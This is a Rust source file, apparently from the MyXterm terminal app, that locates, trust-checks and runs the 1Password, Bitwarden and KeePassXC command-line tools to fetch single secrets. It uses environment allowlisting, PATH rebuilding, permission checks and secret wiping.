#[cfg(unix)]
fn check_dir(
    kind: ProviderKind,
    dir: &Path,
    canonical: &Path,
    found: &Path,
    owner_ok: &dyn Fn(u32) -> bool,
) -> Result<()> {
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    let m = std::fs::metadata(dir).map_err(|_| {
        unsafe_err(
            kind,
            format!("the folder {} can't be checked", dir.display()),
        )
    })?;
    let mode = m.permissions().mode();
    let immediate = Some(dir) == canonical.parent() || Some(dir) == found.parent();
    if !owner_ok(m.uid()) {
        return Err(unsafe_err(
            kind,
            format!(
                "the folder {} belongs to another user (uid {})",
                dir.display(),
                m.uid()
            ),
        ));
    }
    let sticky_root = mode & 0o1000 != 0 && m.uid() == 0;
    if mode & 0o022 != 0 && (immediate || !sticky_root) {
        return Err(unsafe_err(
            kind,
            format!(
                "the folder {} can be written by other users (group/world-writable), so someone else could replace the program; fix with chmod go-w or install it elsewhere",
                dir.display()
            ),
        ));
    }
    Ok(())
}

/// The vendors' standard install directories for this OS, searched before `PATH`.
pub fn standard_dirs(kind: ProviderKind) -> Vec<PathBuf> {
    let mut dirs: Vec<PathBuf> = Vec::new();
    match Os::current() {
        Os::MacOs => {
            dirs.push("/opt/homebrew/bin".into());
            dirs.push("/usr/local/bin".into());
            if kind == ProviderKind::KeePassXc {
                dirs.push("/Applications/KeePassXC.app/Contents/MacOS".into());
            }
        }
        Os::Linux => {
            dirs.push("/usr/bin".into());
            dirs.push("/usr/local/bin".into());
            dirs.push("/snap/bin".into());
        }
        Os::Windows => {
            // Asked of Windows, not read from the environment (F7).
            #[cfg(windows)]
            dirs.extend(myxterm_pm_launch::win::program_files_dir().map(|pf| {
                pf.join(match kind {
                    ProviderKind::OnePassword => "1Password CLI",
                    ProviderKind::Bitwarden => "Bitwarden CLI",
                    ProviderKind::KeePassXc => "KeePassXC",
                })
            }));
        }
        Os::OtherUnix => {
            dirs.push("/usr/local/bin".into());
            dirs.push("/usr/bin".into());
        }
    }
    dirs
}

/// System folders always on the child's `PATH`.
fn system_path_dirs() -> Vec<PathBuf> {
    #[cfg(windows)]
    return myxterm_pm_launch::win::system_dir().into_iter().collect();
    #[cfg(not(windows))]
    ["/usr/bin", "/bin", "/usr/sbin", "/sbin"]
        .iter()
        .map(PathBuf::from)
        .collect()
}

/// First regular file named one of `names` in `dirs`, then in the absolute entries of `path` (relative and empty
/// entries, e.g. `.`, are skipped). Returns the path and whether it came from `dirs`. Trust is decided later by
/// [`inspect`]; an unsafe candidate is reported, not skipped, so the user sees why.
pub fn locate(names: &[String], dirs: &[PathBuf], path: Option<&OsStr>) -> Option<(PathBuf, bool)> {
    let from_path: Vec<PathBuf> = path
        .map(|p| {
            std::env::split_paths(p)
                .filter(|d| d.is_absolute())
                .collect()
        })
        .unwrap_or_default();
    let standard = dirs.iter().map(|d| (d, true));
    let on_path = from_path.iter().map(|d| (d, false));
    for (dir, is_std) in standard.chain(on_path) {
        for name in names {
            let candidate = dir.join(name);
            if std::fs::metadata(&candidate).is_ok_and(|m| m.is_file()) {
                return Some((candidate, is_std));
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------------------------
// Provider trait, fetch context
// ---------------------------------------------------------------------------------------------------------------

/// The broker's one-time masked prompt: `(provider, what is asked)` → the typed secret, or `None` if the user
/// cancelled. Called at most once per fetch.
pub type UnlockPrompt<'a> = &'a (dyn Fn(ProviderKind, &str) -> Option<Secret> + Sync);
/// [`UnlockPrompt`], owned so it can move to a worker thread.
pub type OwnedUnlockPrompt = Box<dyn Fn(ProviderKind, &str) -> Option<Secret> + Send + Sync>;

/// Per-fetch options, borrowed (used on the worker thread).
pub struct FetchContext<'a> {
    pub timeout: Duration,
    pub cancel: Option<&'a Cancel>,
    /// Needed by KeePassXC (database password). Without it a KeePassXC fetch fails with [`Error::Locked`].
    pub unlock: Option<UnlockPrompt<'a>>,
}

impl Default for FetchContext<'_> {
    fn default() -> Self {
        FetchContext {
            timeout: DEFAULT_TIMEOUT,
            cancel: None,
            unlock: None,
        }
    }
}

impl FetchContext<'_> {
    fn cancelled(&self) -> bool {
        self.cancel.is_some_and(Cancel::is_cancelled)
    }
}

/// What [`Provider::available`] found: the confirmed executable and the version it reported.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Version {
    pub identity: ExecIdentity,
    /// First line of `--version`, sanitized.
    pub version: String,
}

/// What the UI's Test reports. Neither the value nor its length (DES-005 §8.1).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TestReport {
    pub version: Version,
}

/// A password manager that can hand out one secret.
pub trait Provider: Send + Sync {
    fn kind(&self) -> ProviderKind;
    /// Finds (once; never again on its own) and inspects the executable. Runs nothing.
    fn identity(&self) -> Result<ExecIdentity>;
    /// The identity the user confirmed, if any.
    fn confirmed(&self) -> Option<ExecIdentity>;
    /// Records the user's confirmation (or clears it). The store persists it; this only sets it in memory.
    fn set_confirmed(&self, identity: Option<ExecIdentity>);
    /// Ok when the executable found now is the confirmed one; else [`Error::Untrusted`]. Runs nothing.
    fn verify(&self) -> Result<ExecIdentity> {
        let found = self.identity()?;
        match self.confirmed() {
            Some(c) if c.same_file(&found) => Ok(found),
            Some(c) => Err(untrusted(
                self.kind(),
                TrustProblem::Changed,
                Some(found),
                Some(c),
            )),
            None => Err(untrusted(
                self.kind(),
                TrustProblem::NotConfirmed,
                Some(found),
                None,
            )),
        }
    }
    /// Whether two equal requests may share one run. Not for a source that gives another secret each time. The queue
    /// joins nothing for a provider that doesn't say so.
    fn joinable(&self, _r: &ExternalRef) -> bool {
        false
    }
    /// Which standing unlock the next fetch would use; requests with different ones are never joined.
    fn unlock_context(&self) -> u64 {
        0
    }
    /// What can be known about the manager's lock without running anything ([`Error::Locked`]). Asked before a connection is
    /// made: a server closes one that waits for an unlock.
    fn ready(&self) -> Result<()> {
        Ok(())
    }
    /// Whether a key that unlocks the manager is kept here (Bitwarden's session key).
    fn has_session(&self) -> bool {
        false
    }
    /// The key a person pasted ([`session_key`]), or `None` to forget the one that is kept, wherever it came from.
    fn set_session(&self, _key: Option<Secret>) {}
    /// The person asked to look for the program again (Test in Credentials). Trust doesn't follow: another file has to be
    /// confirmed.
    fn look_again(&self) {}
    /// Runs `--version` of the confirmed executable. Never touches a vault.
    fn available(&self) -> Result<Version>;
    /// Reads the secret `r` points to with the confirmed executable. The caller has already checked the scope.
    fn fetch(&self, r: &ExternalRef, ctx: &FetchContext<'_>) -> Result<Secret>;
}

/// Checks the CLI is the confirmed one, runs `--version` and fetches once; the secret is wiped before this returns.
pub fn test_source(
    provider: &dyn Provider,
    r: &ExternalRef,
    ctx: &FetchContext<'_>,
) -> Result<TestReport> {
    let version = provider.available()?;
    drop(provider.fetch(r, ctx)?);
    Ok(TestReport { version })
}

/// The three providers, by kind.
pub struct Providers {
    list: [Box<dyn Provider>; ProviderKind::ALL.len()],
}

impl std::fmt::Debug for Providers {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("Providers")
    }
}

impl Default for Providers {
    fn default() -> Self {
        Providers::system()
    }
}

impl Providers {
    /// The real CLIs. Nothing is looked up or run until first use.
    pub fn system() -> Providers {
        Providers {
            list: ProviderKind::ALL.map(|k| Box::new(CliProvider::system(k)) as Box<dyn Provider>),
        }
    }

    pub fn new(
        one_password: Box<dyn Provider>,
        bitwarden: Box<dyn Provider>,
        keepassxc: Box<dyn Provider>,
    ) -> Providers {
        Providers {
            list: [one_password, bitwarden, keepassxc],
        }
    }

    pub fn get(&self, kind: ProviderKind) -> &dyn Provider {
        self.list[kind.index()].as_ref()
    }
}

// ---------------------------------------------------------------------------------------------------------------
// Bitwarden session (F10)
// ---------------------------------------------------------------------------------------------------------------

static LAUNCH_SESSION: std::sync::OnceLock<Option<Secret>> = std::sync::OnceLock::new();

/// Reads `BW_SESSION` from the launch environment once and keeps it in a [`Secret`]. Call early in `main`.
///
/// The variable itself stays in this process's environment block: removing it needs `std::env::remove_var`, which
/// is `unsafe` in Rust 2024 and every MyXterm crate forbids `unsafe`. What MyXterm guarantees instead: it never sets
/// it, never passes it to anything but `bw` (provider runs clear the environment), and blanks it for local shells,
/// `ssh` and every other child it starts ([`CHILD_ENV_BLANK`]).
pub fn capture_launch_session() {
    LAUNCH_SESSION.get_or_init(|| {
        std::env::var_os("BW_SESSION")
            .filter(|v| !v.is_empty())
            .map(|v| Secret::new(v.into_encoded_bytes()))
    });
}

fn launch_session() -> Option<Secret> {
    capture_launch_session();
    LAUNCH_SESSION
        .get()
        .and_then(|s| s.as_ref())
        .map(|s| Secret::from_slice(s.expose()))
}

/// Bitwarden's session key from what a person pasted: the key alone (`bw unlock --raw`) or a line with it, as `bw unlock` prints
/// it. `None`: that is no such key. It is 64 bytes in base64; what is shorter could be a master password, which must not go
/// into a program's environment.
pub fn session_key(pasted: &str) -> Option<Secret> {
    let after = pasted
        .split_once("BW_SESSION=")
        .map_or(pasted, |(_, k)| k)
        .trim();
    let key = match after.strip_prefix(['"', '\'']) {
        Some(quoted) => quoted.split(['"', '\'']).next()?,
        None => after,
    };
    let base64 = |b: u8| b.is_ascii_alphanumeric() || b"+/=".contains(&b);
    ((64..=512).contains(&key.len()) && key.bytes().all(base64))
        .then(|| Secret::from_slice(key.as_bytes()))
}

/// Variables every child MyXterm starts (local shells, `ssh`, tunnels, tools) gets blanked, so a session key from
/// MyXterm's launch environment isn't inherited (F10).
pub const CHILD_ENV_BLANK: &[&str] = &["BW_SESSION"];

// ---------------------------------------------------------------------------------------------------------------
// CliProvider
// ---------------------------------------------------------------------------------------------------------------

/// Where the Bitwarden session key comes from.
enum Session {
    /// The `BW_SESSION` captured once at launch ([`capture_launch_session`]).
    Launch,
    /// What a person pasted, or nothing: forgotten, or Bitwarden said that it unlocks nothing any more.
    Own(Option<Secret>),
}

/// A provider that runs the vendor CLI.
pub struct CliProvider {
    kind: ProviderKind,
    /// An explicit executable (tests, or a path the user chose): no search.
    explicit: Option<PathBuf>,
    /// The executable found by the first lookup. Never re-searched on its own ([`CliProvider::forget`]).
    found: Mutex<Option<(PathBuf, bool)>>,
    confirmed: Mutex<Option<ExecIdentity>>,
    /// One key per process, in memory only.
    session: Mutex<Session>,
    /// Counts the keys: a fetch with one is never joined with a fetch with another.
    sessions: std::sync::atomic::AtomicU64,
}

impl std::fmt::Debug for CliProvider {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("CliProvider")
            .field("kind", &self.kind)
            .field("explicit", &self.explicit)
            .finish_non_exhaustive()
    }
}

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|p| p.into_inner())
}

impl CliProvider {
    /// The installed CLI, found in the standard install directories, then `PATH`, once.
    pub fn system(kind: ProviderKind) -> CliProvider {
        CliProvider {
            kind,
            explicit: None,
            found: Mutex::new(None),
            confirmed: Mutex::new(None),
            session: Mutex::new(Session::Launch),
            sessions: Default::default(),
        }
    }

    /// A specific executable (no search).
    pub fn with_executable(kind: ProviderKind, path: impl Into<PathBuf>) -> CliProvider {
        CliProvider {
            explicit: Some(path.into()),
            ..CliProvider::system(kind)
        }
    }

    /// Bitwarden only: use this session key instead of the one captured at launch (`None` = locked).
    pub fn with_bitwarden_session(self, session: Option<Secret>) -> CliProvider {
        self.set_session(session);
        self
    }

    /// Forgets the found executable so the next [`Provider::identity`] searches again (an explicit user action).
    pub fn forget(&self) {
        *lock(&self.found) = None;
    }

    fn not_installed(&self) -> Error {
        Error::NotInstalled(format!(
            "{} was not found; {}",
            self.kind.cli_name(),
            self.kind.install_hint()
        ))
    }

    fn bitwarden_session(&self) -> Option<Secret> {
        if self.kind != ProviderKind::Bitwarden {
            return None;
        }
        match &*lock(&self.session) {
            Session::Launch => launch_session(),
            Session::Own(s) => s.as_ref().map(|s| Secret::from_slice(s.expose())),
        }
    }

    /// Bitwarden says that `key` unlocks nothing: it isn't kept, unless another one came meanwhile.
    fn drop_session(&self, key: &Secret) {
        if (self.bitwarden_session()).is_some_and(|now| now.expose() == key.expose()) {
            self.set_session(None);
        }
    }

    /// The child's environment: an exact allowlist, a rebuilt `PATH`, English messages.
    fn child_env(&self, id: &ExecIdentity) -> Vec<(OsString, OsString)> {
        let mut env: Vec<(OsString, OsString)> = std::env::vars_os()
            .filter(|(k, _)| keep_env(self.kind, k))
            .collect();
        if let Some(p) = child_path(self.kind, id) {
            env.push(("PATH".into(), p));
        }
        env.push(("LC_MESSAGES".into(), "C".into()));
        env.push(("LANGUAGE".into(), "C".into()));
        if cfg!(windows) && self.kind == ProviderKind::KeePassXc {
            // It would read and write in the console's old code page.
            env.push(("ENCODING_OVERRIDE".into(), "UTF-8".into()));
        }
        env
    }
}

/// `PATH` for the child: the executable's own folders, the vendor's standard folders that pass the folder check,
/// and the system folders. Never the inherited `PATH` (F8: `#!/usr/bin/env node` would search it).
fn child_path(kind: ProviderKind, id: &ExecIdentity) -> Option<OsString> {
    let mut dirs: Vec<PathBuf> = Vec::new();
    for p in [&id.executed, &id.canonical, &id.found_at] {
        if let Some(d) = p.parent()
            && !dirs.iter().any(|x| x == d)
        {
            dirs.push(d.to_path_buf());
        }
    }
    for d in standard_dirs(kind).into_iter().chain(system_path_dirs()) {
        if !dirs.contains(&d) && dir_is_safe(&d) {
            dirs.push(d);
        }
    }
    std::env::join_paths(dirs).ok()
}

fn dir_is_safe(d: &Path) -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        let me = nix::unistd::getuid().as_raw();
        std::fs::metadata(d).is_ok_and(|m| {
            m.is_dir() && (m.uid() == 0 || m.uid() == me) && m.permissions().mode() & 0o022 == 0
        })
    }
    #[cfg(not(unix))]
    {
        // Program Files and System32, from Windows itself.
        d.is_dir()
    }
}

/// Environment variables passed to a provider CLI, by exact name (F9). Everything else is dropped: no
/// `NODE_OPTIONS` (bw is a Node program), `LD_PRELOAD`, `DYLD_*`, `SSH_ASKPASS*`, `MYXTERM_*`, no 1Password
/// service-account or Connect tokens, no debug switches, no inherited `PATH` (rebuilt) or `LC_ALL` (it would
/// override the English messages we ask for).
const ENV_KEEP: &[&str] = &[
    "HOME",
    "USER",
    "LOGNAME",
    "TMPDIR",
    "LANG",
    "LC_CTYPE",
    "XDG_CONFIG_HOME",
    "XDG_DATA_HOME",
    "XDG_CACHE_HOME",
    "XDG_RUNTIME_DIR",
    "DBUS_SESSION_BUS_ADDRESS",
    "HTTPS_PROXY",
    "HTTP_PROXY",
    "NO_PROXY",
    "NODE_EXTRA_CA_CERTS",
    "SSL_CERT_FILE",
    "SSL_CERT_DIR",
];
/// The same for Windows, where names are the same in any case. Without the first two hardly any program starts.
const ENV_KEEP_WINDOWS: &[&str] = &[
    "SYSTEMROOT",
    "SYSTEMDRIVE",
    "TEMP",
    "TMP",
    "USERPROFILE",
    "USERNAME",
    "HOMEDRIVE",
    "HOMEPATH",
    "APPDATA",
    "LOCALAPPDATA",
    "PROGRAMDATA",
];

pub(crate) fn keep_env(kind: ProviderKind, name: &OsStr) -> bool {
    let Some(name) = name.to_str() else {
        return false;
    };
    let folded = name.to_ascii_uppercase();
    let common = ENV_KEEP.iter().any(|k| {
        if k.ends_with("_PROXY") {
            folded == *k // proxy variables are conventionally lower case too
        } else {
            name == *k
        }
    }) || cfg!(windows) && ENV_KEEP_WINDOWS.contains(&folded.as_str());
    common
        || match kind {
            ProviderKind::OnePassword => {
                matches!(name, "OP_ACCOUNT" | "OP_BIOMETRIC_UNLOCK_ENABLED")
            }
            ProviderKind::Bitwarden => name == "BITWARDENCLI_APPDATA_DIR",
            ProviderKind::KeePassXc => false,
        }
}

impl Provider for CliProvider {
    fn kind(&self) -> ProviderKind {
        self.kind
    }

    fn identity(&self) -> Result<ExecIdentity> {
        if let Some(p) = &self.explicit {
            return inspect(self.kind, p, false);
        }
        let mut found = lock(&self.found);
        if found.is_none() {
            *found = Some(
                locate(
                    &self.kind.file_names(Os::current()),
                    &standard_dirs(self.kind),
                    std::env::var_os("PATH").as_deref(),
                )
                .ok_or_else(|| self.not_installed())?,
            );
        }
        let (path, standard) = found.clone().expect("set above");
        drop(found);
        inspect(self.kind, &path, standard).map_err(|e| match e {
            // The pinned file is gone: say so, never search again silently.
            Error::Untrusted(mut u) if u.problem == TrustProblem::Missing => {
                u.confirmed = self.confirmed();
                Error::Untrusted(u)
            }
            other => other,
        })
    }

    fn confirmed(&self) -> Option<ExecIdentity> {
        lock(&self.confirmed).clone()
    }

    fn set_confirmed(&self, identity: Option<ExecIdentity>) {
        *lock(&self.confirmed) = identity;
    }

    /// The same item gives the same password. What unlocks it is the manager's own app or the one session key of this process
    /// ([`Provider::unlock_context`]); a typed database password comes with its request, which is then never joined.
    fn joinable(&self, _r: &ExternalRef) -> bool {
        true
    }

    /// Without a session key Bitwarden can't give anything.
    fn ready(&self) -> Result<()> {
        if self.kind == ProviderKind::Bitwarden && self.bitwarden_session().is_none() {
            return Err(Error::Locked {
                provider: self.kind,
                cli_text: CliText::None,
            });
        }
        Ok(())
    }

    fn has_session(&self) -> bool {
        self.bitwarden_session().is_some()
    }

    fn set_session(&self, key: Option<Secret>) {
        *lock(&self.session) = Session::Own(key);
        self.sessions
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    }

    fn unlock_context(&self) -> u64 {
        self.sessions.load(std::sync::atomic::Ordering::SeqCst)
    }

    fn look_again(&self) {
        self.forget();
    }

    fn available(&self) -> Result<Version> {
        if !SUPPORTED {
            return Err(provider_err(self.kind, Problem::UnsupportedOs));
        }
        let id = self.verify()?;
        let out = runner::run(
            &id,
            &["--version".into()],
            &self.child_env(&id),
            None,
            &FetchContext {
                timeout: PROBE_TIMEOUT,
                ..FetchContext::default()
            },
            self.kind,
        )?;
        if !out.status_ok {
            return Err(Error::Provider {
                provider: self.kind,
                problem: Problem::Exit(out.code),
                cli_text: cli_text(&out.stderr, &[]),
            });
        }
        let first = out.stdout.split(|b| *b == b'\n').next().unwrap_or(&[]);
        let version: String = clean_text(&String::from_utf8_lossy(first))
            .chars()
            .take(64)
            .collect();
        Ok(Version {
            identity: id,
            version: if version.is_empty() {
                "unknown version".into()
            } else {
                version
            },
        })
    }

    fn fetch(&self, r: &ExternalRef, ctx: &FetchContext<'_>) -> Result<Secret> {
        if r.kind() != self.kind {
            return Err(Error::Invalid(format!(
                "a {} reference was sent to {}",
                r.kind(),
                self.kind
            )));
        }
        if !SUPPORTED {
            return Err(provider_err(self.kind, Problem::UnsupportedOs));
        }
        r.validate()?;
        if ctx.cancelled() {
            return Err(Error::Cancelled);
        }
        let id = self.verify()?;
        let mut env = self.child_env(&id);
        let mut stdin_secret: Option<Secret> = None;
        let mut settings: Option<EnglishSettings> = None;
        let mut session: Option<Secret> = None;
        match r {
            ExternalRef::OnePassword { .. } => {}
            ExternalRef::Bitwarden { .. } => {
                let Some(s) = self.bitwarden_session() else {
                    return Err(Error::Locked {
                        provider: self.kind,
                        cli_text: CliText::None,
                    });
                };
                let value = std::str::from_utf8(s.expose()).map_err(|_| Error::Locked {
                    provider: self.kind,
                    cli_text: CliText::None,
                })?;
                // Copied into the child's environment block by std (not wiped; unavoidable with std::process).
                env.push(("BW_SESSION".into(), value.into()));
                session = Some(s);
            }
            ExternalRef::KeePassXc { database_path, .. } => {
                let Some(ask) = ctx.unlock else {
                    return Err(Error::Locked {
                        provider: self.kind,
                        cli_text: CliText::None,
                    });
                };
                let file = database_path
                    .file_name()
                    .map(|f| f.to_string_lossy().into_owned())
                    .unwrap_or_default();
                let what = format!(
                    "Password for the KeePassXC database {file} (sent only to {})",
                    id.executed.display()
                );
                let Some(pw) = ask(self.kind, &what) else {
                    return Err(Error::Cancelled);
                };
                stdin_secret = Some(pw);
                // Without them it would still work, but its messages may be in another language.
                settings = EnglishSettings::new();
                env.extend(settings.iter().flat_map(EnglishSettings::env));
            }
        }
        let out = runner::run(&id, &r.argv(), &env, stdin_secret.as_ref(), ctx, self.kind)?;
        drop(settings);
        if !out.status_ok {
            let stderr = zeroize::Zeroizing::new(String::from_utf8_lossy(&out.stderr).into_owned());
            // No secret reaches the text a person may open: not the typed password, not Bitwarden's key, not what was printed.
            let mut needles: Vec<&[u8]> = (stdin_secret.iter().chain(&session))
                .map(|s| s.expose())
                .collect();
            if !out.stdout.is_empty() {
                needles.push(&out.stdout);
            }
            let shown = zeroize::Zeroizing::new(without_our_own(r, &stderr));
            let shown = cli_text(shown.as_bytes(), &needles);
            // For Bitwarden first what its status says, which needs no words (F16).
            let status = (self.kind == ProviderKind::Bitwarden)
                .then(|| bw_status(&id, &env, ctx))
                .flatten();
            if status.is_some()
                && let Some(s) = &session
            {
                self.drop_session(s);
            }
            let problem = match status.or_else(|| told(r, &stderr)) {
                Some(Recognised::Locked) => {
                    return Err(Error::Locked {
                        provider: self.kind,
                        cli_text: shown,
                    });
                }
                Some(Recognised::SignedOut) => Problem::SignedOut,
                Some(Recognised::As(t)) => Problem::Told(t),
                None => Problem::Exit(out.code),
            };
            return Err(Error::Provider {
                provider: self.kind,
                problem,
                cli_text: shown,
            });
        }
        drop(stdin_secret);
        drop(session);
        let mut bytes = out.stdout;
        trim_one_newline(&mut bytes);
        if bytes.is_empty() {
            return Err(provider_err(self.kind, Problem::Empty));
        }
        if bytes.iter().any(|&b| b < 0x20 || b == 0x7f) {
            return Err(provider_err(self.kind, Problem::BadValue));
        }
        Ok(Secret::new(std::mem::take(&mut *bytes)))
    }
}

/// Settings of our own for one run of `keepassxc-cli`, in a folder only this user can open: English. The language in the person's
/// KeePassXC settings, and on macOS and Windows the system's, counts for its messages more than the environment does (seen
/// with 2.7.10).
struct EnglishSettings(PathBuf);

impl EnglishSettings {
    fn new() -> Option<EnglishSettings> {
        let mut name = [0u8; 16];
        getrandom::fill(&mut name).ok()?;
        let name: String = name.iter().map(|b| format!("{b:02x}")).collect();
        let dir = std::env::temp_dir().join(format!("myxterm-kpxc-{name}"));
        #[cfg_attr(not(unix), allow(unused_mut))]
        let mut make = std::fs::DirBuilder::new();
        #[cfg(unix)]
        std::os::unix::fs::DirBuilderExt::mode(&mut make, 0o700);
        // Fails if anything has that name already.
        make.create(&dir).ok()?;
        let own = EnglishSettings(dir);
        std::fs::write(own.0.join("settings.ini"), "[GUI]\nLanguage=en\n").ok()?;
        Some(own)
    }

    fn env(&self) -> [(OsString, OsString); 2] {
        [
            ("KPXC_CONFIG".into(), self.0.join("settings.ini").into()),
            ("KPXC_CONFIG_LOCAL".into(), self.0.join("local.ini").into()),
        ]
    }
}

impl Drop for EnglishSettings {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// What `bw status` says (prints JSON, needs no secret beyond the session); `None`: neither of the two.
fn bw_status(
    id: &ExecIdentity,
    env: &[(OsString, OsString)],
    ctx: &FetchContext<'_>,
) -> Option<Recognised> {
    let probe = FetchContext {
        timeout: PROBE_TIMEOUT,
        cancel: ctx.cancel,
        unlock: None,
    };
    let Ok(out) = runner::run(
        id,
        &["status".into(), "--nointeraction".into()],
        env,
        None,
        &probe,
        ProviderKind::Bitwarden,
    ) else {
        return None;
    };
    let text = String::from_utf8_lossy(&out.stdout);
    let compact: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    if compact.contains("\"status\":\"locked\"") {
        Some(Recognised::Locked)
    } else if compact.contains("\"status\":\"unauthenticated\"") {
        Some(Recognised::SignedOut)
    } else {
        None
    }
}

/// Removes one trailing `\n` (or `\r\n`), nothing else.
pub(crate) fn trim_one_newline(b: &mut Vec<u8>) {
    if b.last() == Some(&b'\n') {
        b.pop();
        if b.last() == Some(&b'\r') {
            b.pop();
        }
    }
}

/// Unsafe characters removed, whitespace collapsed to single spaces, trimmed.
fn clean_text(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut space = false;
    for ch in s.chars() {
        if ch.is_whitespace() {
            space = !out.is_empty();
            continue;
        }
        if is_unsafe_char(ch) {
            continue;
        }
        if space {
            out.push(' ');
            space = false;
        }
        out.push(ch);
    }
    out
}

/// Untrusted CLI stderr → [`CliText`]. Unsafe characters are removed first; if any `needle` (the typed password, a
/// line of the output), cleaned the same way, occurs in what is left, the whole text is withheld: no partial
/// starring, so no oracle (F13).
pub fn cli_text(raw: &[u8], needles: &[&[u8]]) -> CliText {
    let text = clean_text(&String::from_utf8_lossy(raw));
    if text.is_empty() {
        return CliText::None;
    }
    let squeezed: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    for needle in needles {
        for line in needle.split(|b| *b == b'\n') {
            let n: String = clean_text(&String::from_utf8_lossy(line))
                .chars()
                .filter(|c| !c.is_whitespace())
                .collect();
            if !n.is_empty() && squeezed.contains(&n) {
                return CliText::Withheld;
            }
        }
    }
    let mut capped: String = text.chars().take(MAX_CLI_TEXT).collect();
    if text.chars().count() > MAX_CLI_TEXT {
        capped.push('\u{2026}');
    }
    CliText::Text(capped)
}

// ---------------------------------------------------------------------------------------------------------------
// Process runner
// ---------------------------------------------------------------------------------------------------------------

fn too_slow(kind: ProviderKind, time: Duration) -> Error {
    Error::Timeout(format!(
        "{} didn't answer within {} s; it was stopped",
        kind.cli_name(),
        time.as_secs()
    ))
}

struct RawOutput {
    status_ok: bool,
    code: Option<i32>,
    stdout: zeroize::Zeroizing<Vec<u8>>,
    /// As it was printed: [`cli_text`] makes what may be shown of it.
    stderr: zeroize::Zeroizing<Vec<u8>>,
}

#[cfg(windows)]
mod runner {
    use super::*;
    use myxterm_pm_launch::{Limits, Stop, win};

    /// The same as on the other systems, by `myxterm-pm-launch`. The file is checked and compared once more here and held
    /// closed to changes until its program runs.
    pub(super) fn run(
        id: &ExecIdentity,
        args: &[OsString],
        env: &[(OsString, OsString)],
        stdin_secret: Option<&Secret>,
        ctx: &FetchContext<'_>,
        kind: ProviderKind,
    ) -> Result<RawOutput> {
        let (now, file) = held(kind, &id.found_at, id.standard_dir)?;
        if !now.same_file(id) {
            return Err(untrusted(
                kind,
                TrustProblem::Changed,
                Some(now),
                Some(id.clone()),
            ));
        }
        let mut line = zeroize::Zeroizing::new(Vec::new());
        if let Some(pw) = stdin_secret {
            line.reserve_exact(pw.len() + 1);
            line.extend_from_slice(pw.expose());
            line.push(b'\n');
        }
        let limits = Limits {
            time: ctx.timeout,
            grace: EXIT_GRACE,
            stdout: MAX_STDOUT,
            stderr: MAX_STDERR,
        };
        let out =
            win::run(&file, args, env, &line, &limits, &|| ctx.cancelled()).map_err(|stop| {
                match stop {
                    Stop::Start => provider_err(kind, Problem::Start),
                    Stop::Timeout => too_slow(kind, ctx.timeout),
                    Stop::Cancelled => Error::Cancelled,
                    Stop::TooLarge => provider_err(kind, Problem::TooLarge),
                    Stop::Internal => provider_err(kind, Problem::Internal),
                }
            })?;
        Ok(RawOutput {
            status_ok: out.code == 0,
            code: Some(out.code),
            stdout: out.stdout,
            stderr: out.stderr,
        })
    }
}

#[cfg(unix)]
mod runner {
    use super::*;
    use nix::poll::{PollFd, PollFlags, PollTimeout, poll};
    use std::io::{Read, Write};
    use std::os::fd::AsFd;
    use std::process::{Child, Command, Stdio};
    use std::time::Instant;
    use zeroize::Zeroizing;

    /// Kills the CLI's process group. Only called while the CLI is not reaped: its pid, and so the group id, is
    /// still reserved and can't name someone else's group (F21).
    fn kill_group(child: &mut Child) {
        if let Ok(pid) = i32::try_from(child.id()) {
            let _ = nix::sys::signal::killpg(
                nix::unistd::Pid::from_raw(pid),
                nix::sys::signal::Signal::SIGKILL,
            );
        }
        let _ = child.kill();
        let _ = child.wait();
    }

    fn spawn(cmd: &mut Command, kind: ProviderKind) -> Result<Child> {
        let mut tries = 0;
        loop {
            match cmd.spawn_alone() {
                Ok(c) => return Ok(c),
                // ETXTBSY: the executable was just written (tests, or an updater mid-install); retry briefly.
                Err(e) if e.raw_os_error() == Some(26) && tries < 5 => {
                    tries += 1;
                    std::thread::sleep(Duration::from_millis(20));
                }
                Err(_) => return Err(provider_err(kind, Problem::Start)),
            }
        }
    }

    /// Runs the confirmed executable under `ctx`'s timeout and cancel flag. `stdin_secret` (plus a newline) is
    /// written to the child's stdin, which is then closed. Both pipes are read with `poll` on this thread (no reader
    /// threads to leak). After the CLI exits, helpers holding our pipes get [`EXIT_GRACE`], then our ends close.
    pub(super) fn run(
        id: &ExecIdentity,
        args: &[OsString],
        env: &[(OsString, OsString)],
        stdin_secret: Option<&Secret>,
        ctx: &FetchContext<'_>,
        kind: ProviderKind,
    ) -> Result<RawOutput> {
        let mut cmd = Command::new(&id.executed);
        cmd.args(args)
            .env_clear()
            .envs(env.iter().map(|(k, v)| (k, v)))
            .current_dir("/")
            .stdin(if stdin_secret.is_some() {
                Stdio::piped()
            } else {
                Stdio::null()
            })
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        // Nothing of ours but the three pipes, no terminal to ask in, and a process group of its own, so that timeout and
        // cancel kill the CLI and the helpers it started.
        myxterm_pm_launch::unix::apart(&mut cmd);
        let mut child = spawn(&mut cmd, kind)?;
        drop(cmd);
        if let Some(mut stdin) = child.stdin.take()
            && let Some(pw) = stdin_secret
        {
            let mut line = Zeroizing::new(Vec::with_capacity(pw.len() + 1));
            line.extend_from_slice(pw.expose());
            line.push(b'\n');
            // A tiny write into an empty pipe never blocks; a child that already exited (EPIPE) is reported below.
            let _ = stdin.write_all(&line);
        }
        let (Some(out), Some(err)) = (child.stdout.take(), child.stderr.take()) else {
            kill_group(&mut child);
            return Err(provider_err(kind, Problem::Internal));
        };
        let (mut out, mut err) = (Some(out), Some(err));
        let mut stdout = Zeroizing::new(Vec::with_capacity(MAX_STDOUT));
        let mut stderr = Zeroizing::new(Vec::with_capacity(MAX_STDERR));
